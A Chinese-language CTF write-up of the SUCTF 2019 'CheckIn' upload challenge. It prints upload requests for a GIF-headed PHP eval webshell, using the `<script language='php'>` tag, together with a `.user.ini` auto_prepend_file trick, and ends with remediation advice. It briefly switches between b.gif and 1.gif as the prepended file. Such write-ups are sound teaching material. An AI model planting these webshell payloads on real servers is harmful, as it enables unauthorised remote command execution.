# [SUCTF 2019] CheckIn

## 一、题目概述
![alt text](IMAGE_chechin/image.png)

题目是一个文件上传页面。后端做了三重校验：后缀含 `ph` 的文件被拦截、文件内容必须是真实图片（`exif_imagetype` 检测文件头）、文件内容中不允许出现 `<?`。服务器为 Nginx（OpenResty）环境，`.htaccess` 不可用。

解题思路是：上传一个图片后缀的一句话木马（用图片头 + `<script language="php">` 写法绕过内容检测），再上传 `.user.ini` 配置文件，让目录下自带的 `index.php` 在执行前自动包含这张图片马，从而 getshell 读取 flag。

## 二、漏洞原理

### 1. 文件上传漏洞的成因

后端把用户上传的文件保存到 Web 可访问目录，但校验只做了黑名单和简单的图片头检查，没有限制最终文件能否被当作脚本解析。攻击者一旦把可执行脚本（或可被包含的脚本）传到 Web 目录，就可能通过访问该文件执行任意命令。


## 三、复现步骤

### 1. 环境判断：初步思考

先上传一些文件进行测试：
1. 提交png文件，结果：
```
Your dir uploads/33203907b3921c0b689f8770bc5c6ed2
Your files :
array(4) { [0]=> string(1) "." [1]=> string(2) ".." [2]=> string(5) "1.png" [3]=> string(9) "index.php" }
```
2. 尝试php文件，结果：
```
illegal suffix!
```
3. 改 php 后缀：提示后缀不合法（`ph` 被黑名单过滤）；

4. 进行抓包，尝试对php后缀进行处理
抓包查看响应头 `Server` 字段，确认为 Nginx / OpenResty，因此放弃 `.htaccess` 思路，改用 `.user.ini`。

### 2. 尝试常规图片马，定位过滤层

在burp suite中进行，先上传1.png,进行抓包。


### 3. 使用.user.ini
```
Content-Disposition: form-data; name="uploaded"; 
filename=".user.ini"
Content-Type: image/jpeg
GIF89a
auto_prepend_file=b.gif
```
结果如下：
```
Your dir uploads/6a8c902355fd6302c211fad1c0777686 <br>Your files : <br>array(4) {
  [0]=>
  string(1) "."
  [1]=>
  string(2) ".."
  [2]=>
  string(9) ".user.ini"
  [3]=>
  string(9) "index.php"
}
```
### 4.上传图片马
```php
<?php @eval($_POST['cmd']); ?>
```
- 加图片头后 → 提示内容不合格（`<?` 被内容检测拦截）。
- 文件开头加 GIF 幻数头 `GIF89a` 绕过 `exif_imagetype`

使用
```
Content-Disposition: form-data; name="uploaded"; 
filename="b.gif"
Content-Type: image/jpeg
GIF89a
<script language='php'>@eval($_POST['cmd']);</script>
```
结果：

```
Your dir uploads/6a8c902355fd6302c211fad1c0777686 <br>Your files : <br>array(5) {
  [0]=>
  string(1) "."
  [1]=>
  string(2) ".."
  [2]=>
  string(9) ".user.ini"
  [3]=>
  string(5) "b.gif"
  [4]=>
  string(9) "index.php"
}

```
上传后页面返回上传目录，目录下除了两个上传文件，还自带 `index.php`。

### 5. 使用蚁剑

访问上传目录下的 `index.php`，`.user.ini` 生效后会先自动包含 `1.gif`，图片马被当作 PHP 执行。结果如图:

![alt text](IMAGE_chechin/image-1.png)

### 6.在根目录下找到flag
CTF2{f47046ff-c484-4eb1-b564-23e1d864755e}

## 四、 题目总结

### 1.根据源码可整理出三道检查：

- **后缀**：只能传 jpg / gif / png 等图片后缀，脚本后缀被黑名单封死；
- **文件头**：`exif_imagetype()` 读取文件首字节的图片签名（幻数），非图片文件直接拒绝；
- **内容**：标准 PHP 标签 `<?` 被过滤，常规一句话木马写不进去。

### 2.user.ini和.htaccess介绍
**`.user.ini` 就是一个放网站目录里的 "PHP 自定义配置文件"，作用相当于给这个目录单独改一行 PHP 启动规则。**
举个栗子：
正常情况下，PHP 网站执行一个 `.php` 文件前，不会先去包含别的文件。上传一个 `.user.ini` 进去，里面写一句：
```
auto_prepend_file=1.gif
```
意思是告诉 PHP：**以后在这个目录里跑任何 PHP 脚本之前，先把 `1.gif` 这个文件当作代码跑一遍。**
**.htaccess**：**这个目录里所有 `.gif` 文件，都按 PHP 来解析执行。**

**`.user.ini` 和 `.htaccess`对比**

- **`.htaccess`**：Apache 专用的目录级配置文件，
- **`.user.ini`**：PHP 5.3.0 起支持的基于目录的 INI 配置文件，由 CGI/FastCGI SAPI 处理，Nginx + PHP-FPM 环境生效。

**`.user.ini` 生效的必要条件：**

1. PHP 运行在 FPM/CGI 模式（Nginx 环境通常满足）；
2. 上传目录下**存在可执行的 PHP 文件**（本题`index.php`），`.user.ini` 配置就是作用在它身上；
3. 配置修改后由 `user_ini.cache_ttl` 缓存刷新，默认约 300 秒，可能存在延迟。

### 3. 中国蚁剑
**蚁剑是一个 Webshell 管理工具（一句话木马的客户端）。** 你把一段木马脚本传到服务器上之后，光靠手敲命令很费劲，蚁剑就是连到这个木马，给你一个可视化界面去操作对方服务器。

## 五、防御与总结

### 漏洞成因

- 后缀与内容校验使用黑名单，覆盖面不足；
- 仅检查图片文件头，未对图片做二次渲染或真实内容校验；
- 上传目录与脚本执行目录混用，且目录下存在可执行 PHP 文件；
- 允许上传 `.user.ini`、`.htaccess` 这类可影响解析行为的配置文件。

### 修复建议

1. **后缀白名单**：只允许 jpg / png / gif 等明确图片后缀，而不是过滤 `ph` 这类黑名单；同时校验 MIME 类型和文件头；
2. **文件重命名与隔离目录**：上传文件随机重命名，存入与 Web 脚本分离的目录，禁止用户控制文件名和路径；
3. **上传目录关闭脚本解析**：在 Nginx/Apache 配置中禁止上传目录执行 PHP 脚本；
4. **图片二次渲染**：对上传图片重新生成，剥离其中夹带的脚本代码；
5. **限制配置文件上传**：禁止上传 `.user.ini`、`.htaccess`、`.php` 配置类文件；
6. **最小权限与 open_basedir**：Web 进程低权限运行，用 `open_basedir` 限制可访问目录。

### 关键总结

- 判断用 `.htaccess` 还是 `.user.ini`，先看响应头 `Server`：Apache 走 `.htaccess`，Nginx/PHP-FPM 走 `.user.ini`；
- `.user.ini` 套路成立的关键前提：**目录下有可执行 PHP 文件** + **PHP-FPM/CGI 模式**；

- 当标准 `<?php` 标签被过滤时，可留意 `<script language="php">`、短标签、编码/拼接等替代写法

### 踩坑记录
- 一定要注意上传.user.ini和图片马的路径一定要在相同，否则无法成功，在本题中，查看源码可知，存在op变量，会导致目录不同的情况，要注意多次尝试。
- `.user.ini` 修改后存在缓存延迟，隔一会儿再访问 `index.php`；
- 蚁剑连接地址要带上目录下的 `index.php`，而不是直接连图片马文件；
- `<script language="php">` 写法在新版 PHP（7.4+）已移除，仅老版本环境可用；
